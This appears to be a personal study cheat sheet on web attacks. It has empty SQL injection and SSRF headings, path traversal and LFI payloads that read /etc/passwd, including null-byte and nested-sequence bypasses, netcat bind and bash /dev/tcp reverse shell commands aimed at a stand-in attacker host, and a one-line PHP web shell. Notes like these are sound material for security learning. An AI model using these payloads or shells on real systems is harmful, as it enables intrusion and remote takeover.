# SQL Injection

## Second-order SQL Injection
This is stored SQL Injection

## Out-of-bound SQL Injection

## Blind SQLi
### Boolean-based
### Time-based
### Out-of-Band


# SSRF


# Path Traversal
Path Traversal focuses on accessing files outside the intended directory
http://example.com/images/../../../../etc/passwd
### absolute path
### nested traversal sequences
You might be able to use nested traversal sequences, such as ....// or ....\/. These revert to simple traversal sequences when the inner sequence is stripped.
### encoding
### ...
An application may require the user-supplied filename to start with the expected base folder, such as /var/www/images. In this case, it might be possible to include the required base folder followed by suitable traversal sequences. For example: filename=/var/www/images/../../../etc/passwd
### null byte
An application may require the user-supplied filename to end with an expected file extension, such as .png. In this case, it might be possible to use a null byte to effectively terminate the file path before the required extension. For example: filename=../../../etc/passwd%00.png

# LFI
LFI focuses on the execution of included files
http://example.com/index.php?file=../../../../etc/passwd


![image](https://github.com/user-attachments/assets/22586243-c629-48ee-a77e-a7d0cbece2da)


# RFI
RFI focuses on the execution of any arbitrary file from a remote location.

# RCE

## Bind Shell
We open listener on vulnerable machine

Below command on vulnerable machine:

`nc -lvp 4444 -e /bin/bash`

Below command on attacker machine: 

`nc target_ip 4444`

## Reverse Shell
We open listener on attacker machine and connect to that from vulnerable machine

Below command on attacker machine:

`nc -lvp 4444`

Below command on vulnerable machine:

`bash -i >& /dev/tcp/attacker_ip/4444 0>&1`


https://www.darkrelay.com/post/bind-and-reverse-shells


## Web Shell
Save the below content in a .php file and upload it to vulnerable machine:


`<?php`
`system($_GET['cmd']);`
`?>`

Then try to run commands like this 

`http://target.com/shell.php?cmd=ls`
